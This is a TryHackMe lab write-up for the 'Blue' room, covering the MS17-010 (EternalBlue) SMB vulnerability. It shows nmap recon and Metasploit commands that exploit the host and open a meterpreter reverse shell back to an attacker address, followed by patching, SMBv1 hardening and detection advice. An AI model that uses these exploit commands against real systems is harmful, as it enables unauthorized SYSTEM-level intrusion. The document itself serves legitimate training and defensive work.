# Blue — TryHackMe

**Category:** Windows Exploitation
**Difficulty:** Easy
**Link:** https://tryhackme.com/room/blue

## Overview

Classic introductory Windows box built around **MS17-010 (EternalBlue)** —
the SMBv1 remote code execution vulnerability behind WannaCry and NotPetya.
The objective is unauthenticated RCE via a known, unpatched SMB service.

## Recon

```
$ nmap -sC -sV -oN nmap.txt <target>
```

Key findings:
- `135/tcp`, `139/tcp`, `445/tcp` open — Windows host with SMB exposed
- `nmap`'s SMB scripts (`smb-vuln-ms17-010`) flag the host as vulnerable to
  MS17-010 directly, so no separate vulnerability scan is needed here.
- OS fingerprint points to an older, unpatched Windows 7 build — exactly the
  vintage this CVE targets.

## Exploitation

MS17-010 is well-covered by Metasploit, which is the fastest, most
instructive path here (manual exploitation of this CVE is well-documented
elsewhere and adds little beyond tool familiarity for a room built to teach
Metasploit workflow):

```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS <target>
msf6 > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST <attacker-ip>
msf6 > run
```

This lands a `meterpreter` session running as `NT AUTHORITY\SYSTEM` —
EternalBlue is a kernel-level exploit, so there's no separate privilege
escalation step; the initial foothold *is* full system access.

## Privilege Escalation

Not required — the exploit itself grants SYSTEM. Worth calling out
explicitly in the writeup, though, since it's the whole point of why this
CVE was so severe: no local access or chained exploit needed, just network
reachability to port 445 on an unpatched host.

## Remediation

- Patch: apply MS17-010 (Microsoft's fix has been available since March 2017)
- Defense in depth: disable SMBv1 entirely where legacy compatibility isn't
  required — it should not be reachable from untrusted networks in any
  modern environment
- Network segmentation: SMB (445/tcp) should never be exposed to the
  internet; this is squarely an internal-network-only service
- Detection: EternalBlue has well-known Snort/Suricata signatures and a
  distinctive SMB packet pattern — worth alerting on regardless of patch status

## MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Initial Access | Exploit Public-Facing Application | T1190 |
| Execution | Exploitation for Client Execution | T1203 |
| Privilege Escalation | Exploitation for Privilege Escalation | T1068 |
| Lateral Movement | Exploitation of Remote Services | T1210 |

## Flag

`[REDACTED]` — per TryHackMe's writeup guidelines.
